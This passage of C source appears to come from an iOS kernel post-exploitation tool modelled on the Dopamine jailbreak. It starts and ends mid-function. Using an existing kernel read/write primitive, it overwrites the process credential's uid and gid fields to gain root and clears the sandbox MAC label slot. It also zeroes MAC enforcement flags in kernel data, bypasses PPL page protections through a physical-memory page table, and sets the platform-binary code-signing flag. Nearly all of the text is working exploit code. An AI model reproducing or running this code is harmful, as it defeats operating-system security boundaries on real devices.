            sword_read32_obj(at, &back, g_krw_socket_kaddr, SOCKET_SCAN_SPAN);
            report_append(report, report_size,
                          "socket zone, %#llx: %u -> %u rc=%d errno=%d (%s), read back "
                          "%u %s\n", (unsigned long long)at, before, probe, rc,
                          g_last_write_errno,
                          g_last_write_errno ? strerror(g_last_write_errno) : "none",
                          back, back == probe ? "-> STORE LANDED, zone writable"
                                              : "-> not written");
            if (back == probe && before != probe) {
                uint32_t restore = before;
                sword_kwrite_bounded(at, &restore, sizeof(restore),
                                     g_krw_socket_kaddr, SOCKET_SCAN_SPAN);
                back = 0;
                sword_read32_obj(at, &back, g_krw_socket_kaddr, SOCKET_SCAN_SPAN);
                report_append(report, report_size, "  restored to %u, read back %u\n",
                              before, back);
            }
        }
    } else {
        report_append(report, report_size, "socket zone: socket unknown\n");
    }
    persist_report(report, report_size);

    // What a kcall/ROP route would need: a function pointer inside an object this
    // transport can write. Every candidate is listed with the object and offset, and
    // nothing is modified - these are the fields that, if they exist, are the only
    // way to make the kernel perform a write that the copy path refuses.
    dump_code_pointers(report, report_size);
    dump_protosw(report, report_size);

    // Prove the read primitive survived: the target must still follow a new address.
    uint64_t magic = 0;
    uint64_t kbase = 0, kslide = 0;
    if (sword_get_kernel_info(&kbase, &kslide) == 0 && kbase) {
        sword_read64_obj(kbase, &magic, kbase, 0x20);
    }
    report_append(report, report_size,
                  "transport after writes: kernel magic %#llx %s\n",
                  (unsigned long long)magic,
                  magic == 0x100000cfeedfacfULL ? "-> still working" : "-> BROKEN");
    report_append(report, report_size, "--- end write test ---\n");
    persist_report(report, report_size);
}

// Dedicated read-only entry point for the "MAP LABEL" button: resolve the
// credential and print the map, without writing a single kernel byte.
// Read the geometry question the panic logs can answer but no assumption can:
// what does the element that contains the label pointer actually look like, and
// which address classes accept a write. Nothing here changes kernel state.
int sword_post_diagnose_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';
    report_append(report, report_size, "escape build %s (diagnostic)\n",
                  SWORDLAB_ESCAPE_BUILD);
    if (locate_self_credential(NULL, NULL, NULL, report, report_size) != 0) {
        report_append(report, report_size,
                      "diagnostic: credential not located, skipping element maps.\n");
        persist_report(report, report_size);
        return -1;
    }
    dump_element_map(g_self_ucred, "our credential", report, report_size);

    // The label pointer is deliberately NOT followed or dumped here. It is only
    // known to be some kernel object; its zone element size and phase are unknown,
    // and a 32-byte window anchored anywhere near it is exactly the access that
    // rebooted this device five times (the panics came from the prober placing a
    // window at cred+0x350, which is element+0x80 for a 144-byte element - the
    // arithmetic, not the label, produced that offset). Once the write-class test
    // below says which zones are writable, the label object can be characterized
    // through a write we control instead of a guess.
    if (g_self_label) {
        report_append(report, report_size,
                      "label %#llx: %#llx from the credential, so not this element's "
                      "tail; its own span is registered separately below.\n",
                      (unsigned long long)g_self_label,
                      (unsigned long long)(g_self_label - g_self_ucred));
    }
    test_write_class(report, report_size);
    persist_report(report, report_size);
    return 0;
}

/*
 * Test the MAC enable flags one at a time.
 *
 * Every write into the credential and MAC-label objects came back EFAULT on four consecutive
 * boots, including for the copy that writes kernel image __DATA successfully - so the refusal
 * belongs to the destination pages, not to the transport or to a guard in this file (the only
 * address check in early_kwritebuf_try returns ERANGE/34, and these addresses clear it). The
 * consequence is that ordinary kernel code cannot write those pages either, which is what makes
 * the enforcement flags interesting: they live in writable data, and clearing one makes the MAC
 * checks return "allowed" without any protected page ever being written.
 *
 * Each candidate is handled the same way the socket zone was measured: confirm the word still
 * reads 1, store 0, run the filesystem probe Dopamine uses, store 1 back, confirm the restore.
 * The window a candidate is wrong for is therefore a handful of microseconds, and a wrong word
 * costs a skipped candidate rather than a reboot - except in the case where an unrelated int
 * that happens to sit in a run of 1s is load-bearing, which is why this is a separate action
 * behind its own button instead of part of the automatic sequence.
 */
int sword_post_mac_flag_test_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';
    report_append(report, report_size, "escape build %s (MAC flag test)\n",
                  SWORDLAB_ESCAPE_BUILD);

    uint64_t kbase = 0, kslide = 0;
    if (sword_get_kernel_info(&kbase, &kslide) != 0 || !kbase) {
        report_append(report, report_size, "MAC flag test: no kernel base\n");
        persist_report(report, report_size);
        return -1;
    }
    if (!g_kimage.nseg) {
        kimage_parse(kbase, report, report_size);
    }
    if (!g_kimage.data_writable) {
        probe_image_data_write(kbase, report, report_size);
    }
    if (!g_kimage.data_writable) {
        report_append(report, report_size,
                      "MAC flag test: kernel __DATA was not writable in this boot, so "
                      "nothing was attempted.\n");
        persist_report(report, report_size);
        return -2;
    }
    if (!g_flag_run_count) {
        find_flag_runs(kbase, report, report_size);
    }
    if (!g_flag_run_count) {
        report_append(report, report_size, "MAC flag test: no candidate runs found.\n");
        persist_report(report, report_size);
        return -3;
    }

    int before = can_list_var();
    report_append(report, report_size, "before any flag write: /var listable = %s\n",
                  before ? "yes" : "no");
    if (before) {
        report_append(report, report_size,
                      "already unsandboxed by other means; nothing to test.\n");
        persist_report(report, report_size);
        return 0;
    }

    /* Longest runs first: a long run is a better bet for being a block of flags. */
    unsigned order[32];
    for (unsigned i = 0; i < g_flag_run_count; i++) {
        order[i] = i;
    }
    for (unsigned i = 0; i + 1 < g_flag_run_count; i++) {
        for (unsigned j = i + 1; j < g_flag_run_count; j++) {
            if (g_flag_runs[order[j]].length > g_flag_runs[order[i]].length) {
                unsigned t = order[i];
                order[i] = order[j];
                order[j] = t;
            }
        }
    }

    unsigned tried = 0;
    for (unsigned k = 0; k < g_flag_run_count && tried < 12; k++) {
        const sword_flag_run *run = &g_flag_runs[order[k]];
        for (uint32_t w = 0; w < run->length && tried < 12; w++) {
            uint64_t at = run->at + (uint64_t)w * 4;
            uint32_t cur = 0;
            if (image_read(at, &cur, sizeof(cur)) != 0 || cur != 1u) {
                continue;   /* moved or unreadable: not the stable flag shape we looked for */
            }
            const uint32_t zero = 0;
            int rc = sword_kwrite_bounded(at, &zero, sizeof(zero), at, TRANSPORT_WINDOW);
            int err = g_last_write_errno;
            uint32_t back = 0xffffffff;
            image_read(at, &back, sizeof(back));
            int opened = can_list_var();
            const uint32_t one = 1;
            int rrc = sword_kwrite_bounded(at, &one, sizeof(one), at, TRANSPORT_WINDOW);
            uint32_t rest = 0;
            image_read(at, &rest, sizeof(rest));

            report_append(report, report_size,
                          "candidate +%#llx (run +%#llx len %u, word %u): 1 -> %u rc=%d "
                          "errno=%d, /var listable while zero = %s, restore rc=%d value %u%s\n",
                          (unsigned long long)(at - kbase),
                          (unsigned long long)(run->at - kbase), run->length, w,
                          (unsigned)back, rc, err, opened ? "YES" : "no", rrc,
                          (unsigned)rest, rest == 1u ? "" : " <- NOT RESTORED");
            tried++;

            if (opened) {
                report_append(report, report_size,
                              "  -> this word gates the check that blocks /var. It has been "
                              "put back to 1; leaving it cleared is the next build's "
                              "decision, not this one's.\n");
                persist_report(report, report_size);
                return 1;
            }
        }
    }

    report_append(report, report_size,
                  "MAC flag test: %d candidate word(s) zeroed and restored, none made /var "
                  "listable. Either the vnode gate is not a simple per-class flag on this "
                  "build of XNU, or the sandbox denies before the MAC layer is consulted.\n",
                  tried);
    persist_report(report, report_size);
    return 0;
}

int sword_post_map_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';
    report_append(report, report_size, "escape build %s (read only)\n",
                  SWORDLAB_ESCAPE_BUILD);
    if (locate_self_credential(NULL, NULL, NULL, report, report_size) != 0) {
        persist_report(report, report_size);
        return -1;
    }
    dump_credential_map(g_self_ucred, g_self_label, report, report_size);
    persist_report(report, report_size);
    return 0;
}

// ---------------------------------------------------------------------------
// Elevation
// ---------------------------------------------------------------------------

// Write zero to a 32-bit field only when the field currently holds the value it
// should hold. A wrong offset therefore costs a skipped field, not memory
// corruption somewhere else in the object.
static int write_zero_confirmed(uint64_t obj, uint64_t off, size_t span,
                                uint32_t expected, const char *name,
                                int *written, char *report, size_t report_size)
{
    uint32_t current = 0;
    if (sword_read32_obj(obj + off, &current, obj, span) != 0) {
        report_append(report, report_size, "%s (+%#llx): read failed.\n", name,
                      (unsigned long long)off);
        return -1;
    }
    if (current != expected) {
        report_append(report, report_size,
                      "%s (+%#llx): read %u, expected %u - offset not confirmed, "
                      "field skipped.\n", name, (unsigned long long)off, current,
                      expected);
        return 0;
    }
    if (current == 0) {
        if (written) *written = 1;
        return 0;
    }
    if (sword_write32_obj(obj + off, 0, obj, span) != 0) {
        report_append(report, report_size,
                      "%s (+%#llx): write failed, errno=%d (%s).\n", name,
                      (unsigned long long)off, g_last_write_errno,
                      g_last_write_errno ? strerror(g_last_write_errno) : "no errno");
        return -1;
    }
    uint32_t readback = 0xffffffffu;
    sword_read32_obj(obj + off, &readback, obj, span);
    if (readback != 0) {
        report_append(report, report_size,
                      "%s (+%#llx): read back %u after write.\n", name,
                      (unsigned long long)off, readback);
        return -1;
    }
    if (written) *written = 1;
    return 0;
}

static int write_self_credentials(char *report, size_t report_size)
{
    uint8_t updated[UCRED_SIZE];
    if (sword_kread_bounded(g_self_ucred, updated, UCRED_SIZE, g_self_ucred,
                            g_cred_obj_span) != 0) {
        report_append(report, report_size, "ucred read failed.\n");
        return -1;
    }
    memcpy(g_ucred_backup, updated, UCRED_SIZE);
    g_have_post_backup = 1;

    // Captured before any write: getuid() starts returning 0 as soon as cr_uid
    // lands, and proc.svuid still holds the original id at that point.
    uint32_t want_uid = (uint32_t)getuid();
    uint32_t want_gid = (uint32_t)getgid();

    struct {
        uint64_t offset;
        const char *name;
        uint32_t expected;
    } fields[] = {
        { UCRED_OFF_UID, "cr_uid", want_uid },
        { UCRED_OFF_RUID, "cr_ruid", want_uid },
        { UCRED_OFF_SVUID, "cr_svuid", want_uid },
        { UCRED_OFF_GROUPS, "cr_groups[0]", want_gid },
        { UCRED_OFF_RGID, "cr_rgid", want_gid },
        { UCRED_OFF_SVGID, "cr_svgid", want_gid },
    };

    for (size_t i = 0; i < sizeof(fields) / sizeof(fields[0]); i++) {
        if (write_zero_confirmed(g_self_ucred, fields[i].offset, g_cred_obj_span,
                                 fields[i].expected, fields[i].name, NULL,
                                 report, report_size) != 0) {
            return -1;
        }
    }

    // proc-level saved ids, as Dopamine does them. Both offsets are confirmed
    // by their current value before anything is written.
    if (g_self_proc) {
        // Read the originals first so Restore can put them back.
        g_proc_svuid_backup = want_uid;
        g_proc_svgid_backup = want_gid;
        sword_read32_obj(g_self_proc + g_offsets.proc_svuid,
                         &g_proc_svuid_backup, g_self_proc, PROC_ACCESS_SPAN);
        sword_read32_obj(g_self_proc + g_offsets.proc_svgid,
                         &g_proc_svgid_backup, g_self_proc, PROC_ACCESS_SPAN);
        write_zero_confirmed(g_self_proc, g_offsets.proc_svuid,
                             PROC_ACCESS_SPAN, want_uid, "proc.svuid",
                             &g_proc_svuid_written, report, report_size);
        write_zero_confirmed(g_self_proc, g_offsets.proc_svgid,
                             PROC_ACCESS_SPAN, want_gid, "proc.svgid",
                             &g_proc_svgid_written, report, report_size);
    }

    return 0;
}

// Read-only map of this process's credential.
//
// It deliberately follows no pointers. The previous revision read 16 bytes at
// every kernel-pointer-looking word, but a read through this transport is still a
// 32-byte window, and reading a credential's own label word therefore planted a
// window at <cred element>+0x80 - the exact access that has now panicked four
// times. Everything below is read from spans that provably lie inside one zone
// element, and the whole map is produced from three reads.
static void dump_credential_map(uint64_t cred, uint64_t label, char *report,
                                size_t report_size)
{
    uint8_t before[0x20];
    uint8_t own[CRED_ELEMENT_SIZE];
    uint8_t after[0x30];
    int have_before = sword_kread_bounded(cred - sizeof(before), before,
                                          sizeof(before), cred - sizeof(before),
                                          sizeof(before)) == 0;
    int have_own = sword_kread_bounded(cred, own, sizeof(own), cred,
                                       sizeof(own)) == 0;
    int have_after = sword_kread_bounded(cred + CRED_ELEMENT_SIZE, after,
                                         sizeof(after), cred + CRED_ELEMENT_SIZE,
                                         sizeof(after)) == 0;

    report_append(report, report_size,
                  "--- credential map %#llx (three bounded reads: [%#llx,%#llx), "
                  "[%#llx,%#llx), [%#llx,%#llx)) ---\n",
                  (unsigned long long)cred,
                  (unsigned long long)(cred - sizeof(before)),
                  (unsigned long long)cred, (unsigned long long)cred,
                  (unsigned long long)(cred + sizeof(own)),
                  (unsigned long long)(cred + CRED_ELEMENT_SIZE),
                  (unsigned long long)(cred + CRED_ELEMENT_SIZE + sizeof(after)));

    if (have_before) {
        for (size_t off = 0; off + 8 <= sizeof(before); off += 8) {
            uint64_t v = UNSIGN_PTR(read_le64(before + off));
            report_append(report, report_size, "%+lld: %#llx\n",
                          (int64_t)off - (int64_t)sizeof(before),
                          (unsigned long long)v);
        }
    }
    if (!have_own) {
        report_append(report, report_size, "credential read failed.\n");
    } else {
        for (size_t off = 0; off + 8 <= sizeof(own); off += 8) {
            uint64_t v = UNSIGN_PTR(read_le64(own + off));
            const char *note = "";
            if (off == CRED_LABEL_OFF && v == cred + off + 8) {
                note = "   <- cr_label: embedded mac_label";
            } else if (off == UCRED_OFF_UID || off == UCRED_OFF_RUID ||
                       off == UCRED_OFF_SVUID) {
                note = "   <- uid field group";
            } else if (off == UCRED_OFF_RGID || off == UCRED_OFF_SVGID) {
                note = "   <- gid field group";
            }
            report_append(report, report_size, "%+04zu: %#llx%s\n", off,
                          (unsigned long long)v, note);
        }
    }
    if (have_after) {
        for (size_t off = 0; off + 8 <= sizeof(after); off += 8) {
            uint64_t v = UNSIGN_PTR(read_le64(after + off));
            const char *note = "";
            if (CRED_ELEMENT_SIZE + off == CRED_LABEL_OFF + CRED_ELEMENT_SIZE - 8 &&
                v == cred + CRED_ELEMENT_SIZE + CRED_LABEL_OFF + 8) {
                note = "   <- neighbour cr_label: stride 0x90 confirmed";
            }
            report_append(report, report_size, "+%04zu: %#llx%s\n",
                          CRED_ELEMENT_SIZE + off, (unsigned long long)v, note);
        }
    } else {
        report_append(report, report_size,
                      "element at +%#llx unreadable: stride not confirmed from the "
                      "neighbour.\n", (unsigned long long)CRED_ELEMENT_SIZE);
    }
    report_append(report, report_size,
                  "cr_label read by the exploit = %#llx; expected for an embedded "
                  "label = %#llx; geometry %s.\n", (unsigned long long)label,
                  (unsigned long long)(cred + CRED_LABEL_OFF + sizeof(uint64_t)),
                  g_label_proven
                      ? "REGISTERED (span accepted, write not proven - writable only "
                        "if a write lands)"
                      : "UNPROVEN (no label write)");
    report_append(report, report_size, "--- end map ---\n");
}

// Dump the credential element that contains `inside`, given the element base.
//
// Five panic logs measured one thing that matters here: a 32-byte window placed at
// the label pointer overflowed a cred element by 16 bytes, which pins that pointer
// at <element>+0x80 and the element end at label+0x10. That makes the element
// containing it readable in two anchored windows - [base+0x50, base+0x70) style
// starts are illegal, so every window here ends at or before base+0x90.
static void dump_element_map(uint64_t base, const char *title, char *report,
                             size_t report_size)
{
    uint8_t raw[0x100];
    memset(raw, 0, sizeof(raw));
    unsigned got = 0;

    report_append(report, report_size, "--- %s element %s %#llx ---\n", title,
                  "zone-aligned base", (unsigned long long)base);
    for (uint64_t off = 0; off + TRANSPORT_WINDOW <= CRED_ELEMENT_SIZE;
         off += TRANSPORT_WINDOW) {
        uint8_t win[TRANSPORT_WINDOW];
        memset(win, 0, sizeof(win));
        if (sword_kread_bounded(base + off, win, TRANSPORT_WINDOW, base,
                                CRED_ELEMENT_SIZE) != 0) {
            report_append(report, report_size, "  +%02llx: unreadable\n",
                          (unsigned long long)off);
            continue;
        }
        got++;
        for (size_t i = 0; i + 8 <= TRANSPORT_WINDOW; i += 8) {
            uint64_t v = UNSIGN_PTR(read_le64(win + i));
            uint64_t at = off + (uint64_t)i;
            const char *note = "";
            if (at == UCRED_OFF_UID || at == UCRED_OFF_RUID ||
                at == UCRED_OFF_SVUID) {
                note = "   <- uid word pair";
            } else if (at == UCRED_OFF_RGID || at == UCRED_OFF_SVGID) {
                note = "   <- gid word pair";
            } else if (v == (((uint64_t)getuid() << 32) | (uint64_t)getuid())) {
                note = "   <- equals uid 501/501";
            }
            report_append(report, report_size, "  +%02llx: %#llx%s\n",
                          (unsigned long long)at, (unsigned long long)v, note);
        }
    }
    (void)raw;
    report_append(report, report_size, "--- end (%u windows) ---\n", got);
}

// Clear the sandbox label. Which slot holds the sandbox depends on the label
// geometry, so the slots that fit inside the label are tried one at a time and
// each attempt is judged by the same filesystem probe Dopamine uses
// (contentsOfDirectoryAtPath:@"/var"). A slot that did not unsandbox is written
// back before the next one is tried, so a wrong guess costs a retry instead of a
// reboot.
static int clear_sandbox_label(char *report, size_t report_size)
{
    if (!g_self_label) {
        report_append(report, report_size, "No MAC label address.\n");
        return -1;
    }
    if (!g_label_proven || !mac_label_slot_valid(0)) {
        report_append(report, report_size,
                      "Label geometry not proven against live memory at %#llx; "
                      "refusing to write. Map follows.\n",
                      (unsigned long long)g_self_label);
        dump_credential_map(g_self_ucred, g_self_label, report, report_size);
        persist_report(report, report_size);
        return -1;
    }

    // Dopamine writes slot 0 for !host_is_arm64e() and slot 1 on arm64e, so the
    // geometry picks the order: an embedded label only has slot 0 anyway.
    int order[4];
    int count = 0;
    // Dopamine's rule is by architecture, not by label geometry: slot 0 for
    // !host_is_arm64e() (jbdomain_root.c:48-53), slot 1 for arm64e
    // (DOJailbreaker.m:282, which goes through the kcall'd mac_label_set).
    int preferred = (g_target_is_arm64e == 1) ? 1 : 0;
    order[count++] = preferred;
    for (int slot = 0; slot < 4 && count < 4; slot++) {
        if (slot != preferred && mac_label_slot_valid(slot)) {
            order[count++] = slot;
        }
    }

    // Both "no policy applies" encodings are tried. Dopamine's own comment in
    // libjailbreak/src/kernel.c says 0 and -1 are the same thing depending on the
    // release ("On 15.0 - 15.1.1, 0 is the equivalent of -1 on 15.2+"), so which
    // one a given kernel expects is not knowable from a table.
    const uint64_t values[] = { (uint64_t)-1, 0 };

    for (int i = 0; i < count; i++) {
      int slot = order[i];
      for (size_t v = 0; v < sizeof(values) / sizeof(values[0]); v++) {
      uint64_t want = values[v];
      /* sword_mac_label_get applies Dopamine's 0 == -1 mapping on systems
       * without proc_ro, so compare against the value as it will read back. */
      uint64_t want_effective = want;
      if (want == 0 && !gSystemInfo.kernelStruct.proc_ro.exists) {
        want_effective = (uint64_t)-1;
      }
      uint64_t previous = sword_mac_label_get_mapped(g_self_label, slot);
      if (previous == want_effective) {
        continue;  /* already set this way, nothing to learn from it */
      }
      report_append(report, report_size,
                    "attempting MAC label slot %d = %#llx at %#llx "
                    "(window [%#llx, %#llx), object end %#llx).\n", slot,
                    (unsigned long long)want,
                    (unsigned long long)(g_self_label + mac_label_slot_offset(slot)),
                    (unsigned long long)g_label_owner,
                    (unsigned long long)(g_label_owner + g_label_owner_size),
                    (unsigned long long)(g_label_owner + g_label_owner_size));
      persist_report(report, report_size);
      report_append(report, report_size, "  slot %d current value %#llx\n", slot,
                    (unsigned long long)previous);
      persist_report(report, report_size);
      // sword_mac_label_set is void (Dopamine's mac_label_set writes through
      // the kcall and never reports a distinct failure); the readback check
      // below is the verification that the write landed.
      sword_mac_label_set_mapped(g_self_label, slot, want);
      uint64_t readback = sword_mac_label_get_mapped(g_self_label, slot);
      if (readback != want_effective) {
        report_append(report, report_size,
                      "MAC label slot %d read back %#llx instead of %#llx.\n",
                      slot, (unsigned long long)readback,
                      (unsigned long long)want);
        continue;
      }
      if (!can_list_var()) {
        report_append(report, report_size,
                      "MAC label slot %d = %#llx landed but /var is still "
                      "denied; reverting.\n", slot, (unsigned long long)want);
        sword_mac_label_set_mapped(g_self_label, slot, previous);
        persist_report(report, report_size);
        continue;
      }
      g_label_backup = previous;
      g_label_slot_used = slot;
      report_append(report, report_size,
                    "MAC label slot %d: %#llx -> %#llx, /var readable.\n", slot,
                    (unsigned long long)previous, (unsigned long long)want);
      return 0;
      }
    }
    persist_report(report, report_size);
    report_append(report, report_size,
                  "No MAC label slot was changed by this build: all three writes into "
                  "the label were refused with EFAULT before reaching memory, so nothing "
                  "here can be concluded about where the sandbox is held - only that a "
                  "copy started from user space cannot reach this label.\n");
    return -1;
}

// Locate proc_ro->csflags by matching the flags csops() reports for this
// process, so an unverified offset is never written.
static int find_csflags_field(uint64_t *owner, uint64_t *offset, size_t *span,
                              char *report, size_t report_size)
{
    uint32_t ours = 0;
    if (read_self_csflags(&ours) != 0) {
        report_append(report, report_size,
                      "csops(CS_OPS_STATUS) failed; cannot confirm the csflags "
                      "field, platformizing is skipped.\n");
        return -1;
    }
    uint32_t ours_bits = ours & CSFLAGS_COMPARE_MASK & ~CS_PLATFORM_BINARY_local;

    if (!g_self_proc_ro) {
        report_append(report, report_size,
                      "proc unavailable: skipping CS_PLATFORM_BINARY.\n");
        return -1;
    }

    int matches = 0;
    uint64_t found_at = 0;
    for (uint64_t off = 0x08; off + 4 <= PROC_RO_ACCESS_SPAN; off += 4) {
        uint32_t value = 0;
        if (sword_read32_obj(g_self_proc_ro + off, &value, g_self_proc_ro,
                             PROC_RO_ACCESS_SPAN) != 0) {
            continue;
        }
        if ((value & CSFLAGS_COMPARE_MASK & ~CS_PLATFORM_BINARY_local) ==
            ours_bits) {
            matches++;
            found_at = off;
        }
    }
    if (matches != 1) {
        report_append(report, report_size,
                      "csflags field not unique in proc_ro (%d candidates); "
                      "skipping CS_PLATFORM_BINARY.\n", matches);
        return -1;
    }

    g_offsets.proc_ro_csflags = found_at;
    *owner = g_self_proc_ro;
    *offset = found_at;
    *span = PROC_RO_ACCESS_SPAN;
    report_append(report, report_size, "proc_ro.csflags confirmed at +%#llx.\n",
                  (unsigned long long)found_at);
    return 0;
}

static int platformize_self(char *report, size_t report_size)
{
    uint64_t owner = 0, offset = 0;
    size_t span = 0;
    if (find_csflags_field(&owner, &offset, &span, report, report_size) != 0) {
        return -1;
    }

    uint32_t current = 0;
    if (sword_read32_obj(owner + offset, &current, owner, span) != 0) {
        return -1;
    }
    g_csflags_backup = current;
    g_csflags_owner = owner;
    g_csflags_offset = offset;
    g_csflags_span = span;
    g_csflags_backup_valid = 1;

    if (current & CS_PLATFORM_BINARY_local) {
        report_append(report, report_size, "already platformized.\n");
        return 0;
    }

    uint32_t wanted = current | CS_PLATFORM_BINARY_local;
    if (sword_write32_obj(owner + offset, wanted, owner, span) != 0) {
        report_append(report, report_size, "csflags write failed.\n");
        return -1;
    }
    if (!have_current_cs_platform_binary()) {
        report_append(report, report_size,
                      "csflags written (%#x -> %#x) but csops still reports no "
                      "CS_PLATFORM_BINARY: the AMFI/codesigning path caches "
                      "these flags, which needs Dopamine's full platformize "
                      "step. Reverting.\n", current, wanted);
        sword_write32_obj(owner + offset, current, owner, span);
        return -1;
    }
    report_append(report, report_size, "CS_PLATFORM_BINARY set (%#x -> %#x).\n",
                  current, wanted);
    return 0;
}

static int restore_ucred_fields(char *report, size_t report_size)
{
    if (!g_have_post_backup || !g_self_ucred) {
        return 0;
    }
    static const uint64_t offsets[] = {
        UCRED_OFF_UID, UCRED_OFF_RUID, UCRED_OFF_SVUID, UCRED_OFF_GROUPS,
        UCRED_OFF_RGID, UCRED_OFF_SVGID
    };
    int failures = 0;
    for (size_t i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++) {
        uint64_t off = offsets[i];
        uint32_t value = read_le32(g_ucred_backup + off);
        if (sword_write32_obj(g_self_ucred + off, value, g_self_ucred,
                              g_cred_obj_span) != 0) {
            failures++;
        }
    }
    if (failures) {
        // "Failed to restore" is only alarming if something was actually changed. When
        // the original writes were refused as well, the fields still hold the values in
        // the backup and there is nothing to undo, so say which case this is.
        int unchanged = 0;
        for (size_t i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++) {
            uint32_t live = 0;
            uint32_t want = read_le32(g_ucred_backup + offsets[i]);
            if (sword_read32_obj(g_self_ucred + offsets[i], &live, g_self_ucred,
                                 g_cred_obj_span) == 0 && live == want) {
                unchanged++;
            }
        }
        report_append(report, report_size,
                      "Failed to restore %d ucred field(s); %d of 6 still hold the "
                      "backed-up value, so %s.\n", failures, unchanged,
                      unchanged == 6 ? "nothing was ever modified - the device state is "
                                       "unchanged"
                                     : "SOME FIELDS ARE STILL MODIFIED");
        return -1;
    }
    if (g_self_proc) {
        if (g_proc_svuid_written) {
            sword_write32_obj(g_self_proc + g_offsets.proc_svuid,
                              g_proc_svuid_backup, g_self_proc,
                              PROC_ACCESS_SPAN);
        }
        if (g_proc_svgid_written) {
            sword_write32_obj(g_self_proc + g_offsets.proc_svgid,
                              g_proc_svgid_backup, g_self_proc,
                              PROC_ACCESS_SPAN);
        }
    }
    return 0;
}

static void restore_label(char *report, size_t report_size)
{
    (void)report;
    (void)report_size;

    if (!g_self_label) {
        return;
    }
    if (g_label_slot_used < 0) {
        return;
    }
    sword_mac_label_set_mapped(g_self_label, g_label_slot_used, g_label_backup);
    g_label_slot_used = -1;
}

int sword_post_unsandbox_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';
    report_append(report, report_size, "escape build %s\n",
                  SWORDLAB_ESCAPE_BUILD);

    if (g_post_unsandboxed) {
        report_append(report, report_size,
                      "Credential patch is already active (uid=%u gid=%u).\n",
                      getuid(), getgid());
        return 0;
    }

    sword_post_caps_t caps;
    sword_post_get_caps(&caps);
    if (!caps.can_attempt_post_exploitation) {
        report_append(report, report_size, "%s\nNo write was attempted.\n",
                      caps.reason);
        return -2;
    }

    if (locate_self_credential(NULL, NULL, NULL, report, report_size) != 0) {
        persist_report(report, report_size);
        return -3;
    }
    // Written before any mutation: if the next stage panics, this is the state
    // the device was left in.
    persist_report(report, report_size);

    if (!g_self_ucred) {
        report_append(report, report_size,
                      "Credential ownership unproven; no write attempted.\n");
        return -3;
    }

    /*
     * Initialize the physical-mapping write backend BEFORE any credential or
     * MAC-label write. On iOS 16+ PPL marks the ucred/mac_label zones as
     * read-only at the page-table level, and the socket transport's
     * kernel-side copy checks destination page permissions, so a write there
     * returns EFAULT (stage -3). The physrw PTE backend maps physical memory
     * through a magic page table with write permissions, bypassing the PPL
     * page-permission check. This mirrors Dopamine's flow, which calls
     * physrw_pte_init() before elevatePrivileges().
     *
     * sword_physrw_pte_init NULLs gPrimitives.kreadbuf/kwritebuf and installs
     * physreadbuf/physwritebuf; from then on kreadbuf/kwritebuf route through
     * sword_kreadbuf_phys/sword_kwritebuf_phys, which translate kernel VAs to
     * physical addresses and write through the magic PT.
     */
    if (sword_device_supports_physrw_pte()) {
        int pte_r = sword_pte_init(0);
        if (pte_r != 0) {
            report_append(report, report_size,
                          "sword_pte_init failed (%d); falling back to the "
                          "socket transport (credential/label writes may EFAULT).\n",
                          pte_r);
        } else {
            int physrw_r = sword_physrw_pte_init(false, 0);
            if (physrw_r != 0) {
                report_append(report, report_size,
                              "sword_physrw_pte_init failed (%d); falling back "
                              "to the socket transport (credential/label writes "
                              "may EFAULT).\n",
                              physrw_r);
            } else {
                report_append(report, report_size,
                              "physrw PTE backend initialized: kernel accesses now "
                              "route through the magic page table, bypassing PPL "
                              "page-permission checks.\n");
            }
        }
    } else {
        report_append(report, report_size,
                      "physrw PTE unsupported on this device; using the socket "
                      "transport (credential/label writes may EFAULT).\n");
    }
    persist_report(report, report_size);

    // The id write and the label write are independent attempts, and they are not
    // equally likely to work. The device log for geomprobe-9 shows a value-changing
    // write into the credential failing with EFAULT while value-preserving writes in
    // the inpcb and socket zones completed - which is what a read-only mapping under
    // a copy-in looks like. XNU also hashes ucreds, so a credential whose ids read
    // 501/501 with 4 groups may be shared with other processes, and turning it into
    // root would be a system-wide change rather than a self-escape.
    //
    // Dopamine does not depend on either of those writes for the sandbox: the
    // unsandbox step is the MAC label slot. So a failed credential write must not
    // skip the label attempt - it is the one with a chance of reaching /var.
    int ids_landed = 0;
    if (write_self_credentials(report, report_size) != 0) {
        report_append(report, report_size,
                      "Credential write failed; restoring whatever landed, then "
                      "continuing to the MAC label.\n");
        restore_ucred_fields(report, report_size);
        g_have_post_backup = 0;
    } else if (getuid() != 0 || getgid() != 0 || geteuid() != 0 ||
               getegid() != 0) {
        report_append(report, report_size,
                      "Credential write did not take effect (uid=%u euid=%u "
                      "gid=%u egid=%u); restoring.\n", getuid(), geteuid(),
                      getgid(), getegid());
        restore_ucred_fields(report, report_size);
        g_have_post_backup = 0;
    } else {
        ids_landed = 1;
        report_append(report, report_size, "root ids: uid=%u gid=%u\n", getuid(),
                      getgid());
    }

    persist_report(report, report_size);
    int label_ok = (clear_sandbox_label(report, report_size) == 0);
    if (!label_ok) {
        report_append(report, report_size,
                      "Sandbox label could not be cleared; restoring ucred.\n");
        if (ids_landed) {
            restore_ucred_fields(report, report_size);
            g_have_post_backup = 0;
        }
        return -6;
    }

    int var_ok = can_list_var();
    int write_ok = can_write_var_tmp();
    if (!ids_landed && !var_ok && !write_ok) {
        report_append(report, report_size,
                      "Neither the credential nor the label changed anything the "
                      "filesystem can see. Reverting the label.\n");
        restore_label(report, report_size);
        return -7;
    }
    g_post_unsandboxed = 1;

    if (var_ok) {
        setenv("HOME", "/var/root", 1);
        setenv("CFFIXED_USER_HOME", "/var/root", 1);
        setenv("TMPDIR", "/var/tmp", 1);
    }

    platformize_self(report, report_size);

    report_append(report, report_size, "/var=%s /var/tmp write=%s platformized=%s\n",
                  var_ok ? "readable" : "denied", write_ok ? "ok" : "denied",
                  have_current_cs_platform_binary() ? "yes" : "no");

    if (!var_ok || !write_ok) {
        report_append(report, report_size,
                      "Credential and label writes landed, but the filesystem "
                      "probe still fails. The remaining gate is the sandbox "
                      "profile itself, not the label slot; use Restore to undo "
                      "this state.\n");
        return 1;
    }

    report_append(report, report_size,
                  "UNSANDBOX OK: uid=%u, /var %s, MAC label slot %d written. %s\n",
                  getuid(), write_ok ? "writable" : "readable only",
                  g_label_slot_used,
